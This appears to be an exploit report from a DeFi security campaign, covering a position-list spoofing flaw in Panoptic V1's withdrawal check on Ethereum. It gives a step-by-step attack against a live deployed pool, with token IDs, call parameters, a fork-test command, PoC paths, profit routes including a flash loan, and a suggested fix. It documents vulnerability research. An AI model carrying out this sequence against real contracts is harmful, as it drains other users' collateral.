# Panoptic V1 — TokenId XOR position-list spoofing drains tracked WAAC collateral from legacy pool 0x7ee9

## Protocol
- **Target:** Panoptic V1 (queue rank 1663, wave 34 agent 08)
- **Category / track:** Options / `basis-options`
- **Chains:** Ethereum (exploit), Base, Unichain (full discovery)
- **Exploit chain:** Ethereum mainnet (chain ID 1)
- **Panoptic V1 core (all 3 chains):** Factory `0x000000000000010a1DEc6c46371A28A071F8bb01`; SemiFungiblePositionManager `0x0000000000000DEdEDdD16227aA3D836C5753194`; PanopticMath `0x000000000001CD07e625A9e225C37BEA50b3F441`; PanopticPool impl `0x0000000000001B1A7fe31692d107cAA42fb06862`; CollateralTracker impl `0x000000000001931ac40ff8b16F08E47D2A7CD650` (all Etherscan-verified solc 0.8.28; `panoptic-labs/panoptic-v1-core` branch v1.0.x commit `df4dc38`).
- **Exploited pool:** PanopticPool `0x0000000000007ee9f95090e9Dc21E3D61B6997b2` (EIP-1167 clone → Pool impl `0x1B1A…`)
  - CT0 `0x49d49dfaE00984a54B02f2EC54C83866bF3DB55C` asset WAAC `0x30aE41D5f9988D359c733232C6c693c0e645C77E` (Wrapped AyeAyeCoin, **0 decimals**, pool balance 4 WAAC)
  - CT1 `0xdFdecC4948F19a3062Ef260d76F9EfE3d21aa7E4` asset WETH `0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2` (pool balance 7 wei WETH)
  - Uniswap v3 pool `0xebA623e4F5c7735427a9EF491ecEE082DD4bF6CE` (WAAC/WETH, fee 10000 = 1%, tickSpacing 200, tick 330525, liquidity 3700174570818; reserves 471,952 WAAC / 74.390473913444421859 WETH)
  - Factory creation tx `0x189934c77b13f5c02794762d04b77942e8935044bb0202e7aac3c76a1253a4f7` block 21389983
- **Pinned state:** Ethereum block **26725274** (timestamp 1798418039, baseFeePerGas 42,533,021 wei ≈ 0.0425 gwei); live re-check block 26725772 still has CT0 `s_poolAssets=2` WAAC and pool balance 4 WAAC. Gas price at scan ≈ 0.039–0.0425 gwei (very low).

## Bug
Panoptic V1 and V1.1 only validate an option `positionIdList` by an **order-independent XOR fingerprint plus a leg count**:

- `PanopticPool._validatePositionList(address account, TokenId[] calldata positionIdList, uint256 offset)` (`contracts/PanopticPool.sol` lines 1266–1293):
  - for each tokenId, `fingerprintIncomingList = PanopticMath.updatePositionsHash(fingerprintIncomingList, tokenId, ADD)`;
  - `updatePositionsHash` = `uint248(existingHash) ^ (uint248(keccak256(abi.encode(tokenId))))` and adds `tokenId.countLegs()` into the top 8 bits;
  - reverts only if the final fingerprint != `s_positionsHash[account]`.
- There is **no ownership check, no check that each tokenId is an existing position of the account, and no per-leg validation**. Because XOR is linear over GF(2), an attacker can mine arbitrary filler tokenIds whose hashes collide with a target position's fingerprint while matching the leg count.
- `CollateralTracker.withdraw(assets, receiver, owner, positionIdList)` (4-arg V1 overload, lines 546–579) burns shares, then executes checked `s_poolAssets -= uint128(assets)`, then calls `s_panopticPool.validateCollateralWithdrawable(owner, positionIdList)`, then transfers underlying from the PanopticPool to the receiver.
  - The checked subtraction caps `assets` at the pool's **tracked** `s_poolAssets`, so untracked wallet surplus cannot be taken (the main pool `0x305b…` with `s_poolAssets=0` and ~$3,400 actual surplus reverts with panic `0x11`).
  - However, the spoofed list makes `validateCollateralWithdrawable` accept the withdrawal even while the attacker holds open short option positions, allowing them to withdraw all tracked idle collateral instead of only their locked/collateralized share.
- The same flaw class is the August 2025 whitehat rescue vulnerability in Panoptic; it remains live in the legacy V1/V1.1 deployed code.

## Path / reproduction
- **PoC:** `research/campaigns/remaining-defi-categories/waves/wave_34/work/panoptic-v1/fuzz/test/TestWAAC.t.sol`
  - Helpers: `spoof_v1_waac.json` in `work/panoptic-v1/evidence/` (target T1, filler, 130-entry spoof list).
- **Run (local fork; short test <60 s):**
  ```bash
  cd research/campaigns/remaining-defi-categories/waves/wave_34/work/panoptic-v1/fuzz
  export FORK="https://lb.drpc.org/ogrpc?network=ethereum&dkey=$DRPC_API_KEY"
  forge test --fork-url "$FORK" --fork-block-number 26725274 --match-test test_waac_exploit_minimal -vv
  ```
  Result: `1 passed`; `ct0_poolAssets_after: 14`, `withdraw_assets: 14`, `profit_waac: 2`, `pool_before: 4`, `pool_after: 2`, gas **3,549,120**.
  Also `test_waac_sell_2` / `test_waac_sell_100` PASS to verify exit liquidity via Uniswap SwapRouter.
- **Attack sequence on deployed code (unprivileged EOA `0xBEEF…`, no roles/admin, no model change except test `vm.store` funding of the attacker's own WAAC/WETH):**
  1. **Funding / deposit:** Acquire 12 WAAC and 2e9 wei WETH; wrap WETH; `WETH.approve(CT1)`, `CT1.deposit(2e9, attacker)` (raises CT1 `s_poolAssets` so the mint's WETH `swappedAmount` is covered); `WAAC.approve(CT0)`, `CT0.deposit(12, attacker)`. CT0 `s_poolAssets = 2 + 12 = 14`.
  2. **Mint short leg T1:** `T1 = 2550412773238591709918794151367` = `poolId 0xc8eba623e4f5c7` (WAAC/WETH, tickSpacing 200), leg0 `asset=0 ratio=1 isLong=0 tokenType=0 riskPartner=0 strike=200000 width=2`. Call `PanopticPool.mintOptions([T1], 3, 0, -887272, 887272)`. CT0 `s_poolAssets` remains 14, `s_inAMM` becomes 3; CT0 mints ~? shares to attacker (premium/commission share credit) and the attacker's `convertToAssets(balanceOf)` reaches ~14.8 WAAC.
  3. **Build spoof list:** `spoof` = 130 tokenIds: filler `2550563888966043538565632423367` (same poolId/ts200, strike 202000, leg count 1) + 129 zero-leg random tokenIds mined by GF(2) Gaussian elimination so `XOR(keccak(tokenId)&2^248-1)` equals `keccak(T1)&2^248-1` and total `countLegs=1`. Verified `updatePositionsHash(spoof) == updatePositionsHash([T1])`.
  4. **Spoofed withdraw:** `a0 = min(CT0.convertToAssets(CT0.balanceOf(attacker)), CT0.getPoolData().poolAssets)` = 14 WAAC. Call `CT0.withdraw(14, attacker, attacker, spoof)` (4-arg overload). Checked subtraction `s_poolAssets 14 − 14 = 0` passes; `validateCollateralWithdrawable` hashes the spoof list to the same fingerprint as `[T1]` and accepts; `s_underlyingToken.safeTransferFrom(PanopticPool, attacker, 14 WAAC)` transfers 14 WAAC out.
  5. **Net:** attacker started with 12 WAAC, ends with 14 WAAC = **+2 WAAC**; pool actual WAAC falls 4 → 2 (the 2 untracked WAAC surplus remains unreachable because `s_poolAssets=0`).

## Before/after state

| State at Ethereum block 26725274 | Before | After PoC |
|---|---:|---:|
| CT0 `0x49d4…` `getPoolData().poolAssets` | 2 WAAC | 0 WAAC |
| CT0 `s_inAMM` | 0 | 3 WAAC (phantom accounting / open short T1) |
| PanopticPool `0x7ee9…` actual WAAC balance | 4 WAAC ($1.410 at Uniswap spot) | 2 WAAC ($0.705) |
| CT0 totalSupply / totalAssets | 1,961,677 / 2 WAAC | ~? / 3 WAAC (s_inAMM only) |
| Attacker WAAC balance | 12 WAAC (funded) | 14 WAAC |
| Attacker net WAAC | 0 | **+2 WAAC** |
| Pool WETH balance | 7 wei | 7 wei + attacker CT1 deposit 2e9 wei WETH (CT1 shares locked/open; WETH loss ≤2e9 wei ≈ $0.000003) |
| Untracked WAAC surplus | 2 WAAC | 2 WAAC (still stuck) |

Note: the WAAC pool is the only V1 pool with material tracked `s_poolAssets`; total tracked `s_poolAssets` across all 197 V1 pools is **$0.843** (WAAC 2 units `$0.716` at DefiLlama, WETH $0.0457, USDC $0.0306, BITCOIN $0.0265, remainder dust). The actual residual token balances in V1 pools are ~$3,510.60, but $3,509.76 is untracked wallet surplus protected by the checked `s_poolAssets` cap and cannot be withdrawn.

## Economics (net after gas, fees, slippage)
At pinned block 26725274:
- **WAAC market/liquidity:** Uniswap v3 pool `0xeba6…` only WAAC/WETH pool on the factory (fee tiers 100/500/3000 return 0 address; 10000 active). slot0 sqrtPriceX96 `1190686762627567484094655015723041732`; raw price 2.258582107573858e14 wei WETH per 1 WAAC (WAAC has 0 decimals) = **0.000225858 WETH = $0.35254/WAAC** at ETH $1,560.90; DefiLlama shows $0.358205. Pool depth 471,952 WAAC / 74.39 WETH; 14 WAAC is negligible price impact.
- **Extraction:** 2 WAAC = **$0.7050** gross at Uniswap spot (2 × $0.35254). Due to 0-decimal WAAC and 1% fee rounding (`fee = ceil(amount*1%)`), selling 14 WAAC costs a full **1 WAAC fee** (13 WAAC swapped): `quoteExactInputSingle(WAAC→WETH, 14 WAAC) = 0.002936001717114454 WETH = $4.582805`. For comparison selling 12 WAAC returns `0.002484329324823051 WETH = $3.877790`; marginal value of the 2 stolen WAAC when combined with an existing 12-WAAC position = **$0.7050**.
- **Gas:** PoC test gas **3,549,120** (includes wrapping 2e9 wei WETH, approvals, CT1 deposit 2e9 wei, CT0 deposit 12 WAAC, mintOptions, 4-arg withdraw with 130-entry spoof list; excludes external Uniswap swaps/tx intrinsic). At pin baseFee 42,533,021 wei: `3,549,120 × 42,533,021 = 0.00015095 ETH = $0.2356`. Adding buy/sell swaps and per-tx intrinsic cost, estimate **≤4.0M gas → ≤0.0001701 ETH = $0.2656** at pin basefee; at latest basefee 39,126,575 wei → $0.244.
- **Realization routes:**
  1. **Existing WAAC holder (best):** hold 12 WAAC baseline; exploit turns 12 → 14; selling 14 instead of 12 adds 2 WAAC × $0.35254 = **+$0.7050** gross minus gas $0.24–0.25 = **+$0.45–0.47 net**. No flash fee, no buy/sell spread beyond existing position; fee bucket unchanged (1 WAAC for both 12 and 14).
  2. **Buy 12 WAAC, exploit, sell 14 WAAC:** `quoteExactOutputSingle(WETH→WAAC, 12)` costs `0.002737808720077291 WETH = $4.273446`; selling 14 returns `0.002936001717114454 WETH = $4.582805`; cycle gross **+0.000198192997037163 WETH = +$0.30936**. Minus estimated gas $0.263 at pin = **+$0.046 net**; at latest basefee $0.244 = **+$0.065 net**.
  3. **Uniswap v3 flash loan 12 WAAC from pool 0xeba6:** flash fee = `ceil(12 × 1%) = 1 WAAC` (0 decimals); exploit 12→14, repay 13, keep 1 WAAC value **$0.35254**; gas ~3.7M ≈ $0.246 at pin → **+$0.106 net**, but a standalone 1 WAAC sale also rounds its 1% fee to 1 WAAC and returns 0 WETH, so realization requires existing WAAC inventory or combining the sale; not a clean standalone cash route.
- **Breakeven / sensitivity:** buy/sell cycle is positive only while basefee ≲ `0.000198193 ETH / 4.0M gas = 4.95e-11 ETH/gas = 0.0495 gwei` at ETH $1,560.90 (current pin 0.0425 gwei, latest 0.0391 gwei). Existing-holder route remains positive up to ≈0.11–0.12 gwei. Absolute profit is small ($0.05–$0.47) and gas-price sensitive, hence confidence **LOW**.
- **Capital:** 12 WAAC (~$4.23) + 2e9 wei WETH (~$0.000003) for the single-pool route; capital is recovered in the same transaction/sequence except tiny WETH cost. No flash fee required for holder route; no bridging, no lockup beyond tx.

## PoC / evidence files
- `waves/wave_34/work/panoptic-v1/fuzz/test/TestWAAC.t.sol` — deployed-code WAAC PoC + sell tests.
- `waves/wave_34/work/panoptic-v1/fuzz/test/FuzzHarness.t.sol` — 1000-run fuzz + known-positive control on main pool `0x305b` (CI run `52204060939`, artifact `ci-artifacts/run-52204060939/.../ci-output/fuzz.log`).
- `waves/wave_34/work/panoptic-v1/fuzz/test/SpoofDrain.t.sol` — negative control main pool revert panic `0x11`.
- `waves/wave_34/work/panoptic-v1/evidence/` — `spoof_v1_waac.json`, `pool_assets_ethereum.json`, `state_ethereum.json`, `balances_priced.json`, `deployment_code_scan.json`, `code_verification.json`, `pools.json`.
- `addresses/panoptic-v1.json` — 606-row complete deployment map/lineage.
- Result JSON: `waves/wave_34/results/panoptic-v1.json` (verdict `EXTRACTABLE`, confidence `LOW`).

## Risks / caveats
- Tiny absolute economics ($0.05–$0.47 net) and basefee sensitivity; the exploit is only profitable for a 0-decimal WAAC holder or at low gas; a new buyer/seller margin is ~$0.04–$0.06.
- The 1% Uniswap pool fee rounds up to 1 whole WAAC on small sells (0 decimals); actual realized value depends on whether the attacker already holds WAAC or can batch sells. Any futher WAAC holder selling their whole stack bears the same 1 WAAC rounding bucket, preserving the 2-WAAC marginal gain.
- Only tracked `s_poolAssets` is extractable; untracked surplus $3,509.76 across V1 (including main pool `0x305b` ~$3,416) is not reachable due checked subtraction.
- `isSafeMode`/oracle not applicable to this pool's covered mint; Uniswap v3 TWAP not manipulated; live state rechecked at block 26725772 still shows `s_poolAssets=2`, pool WAAC=4 (pool can be drained by any actor at any time).
- CI dispatch for the WAAC PoC (`waacpoc`) hit GitHub API HTTP 403 rate limit after branch push; local short fork test (<60 s test execution) verified with deployed code. The earlier V1 fuzz/known-positive CI run `52204060939` is unaffected.

## Suggested fix
- Validate every tokenId in a provided positionIdList: verify it is owned/registered for `msg.sender`/account, verify each leg is a real leg of the position (not merely a hash/leg-count fingerprint), and compare a canonical sorted list/hash with the actual stored positions rather than order-independent XOR.
- Re-check full collateral/solvency using the user's actual on-chain position registry rather than caller-supplied tokenIds; never accept caller-controlled position lists as the sole basis for withdrawal eligibility.
- Consider storing a per-account set/list of open tokenIds (or require a per-position burn/close proof) and add a regression test that a colliding spoofed tokenId list reverts with `InputListFail` on withdraw.
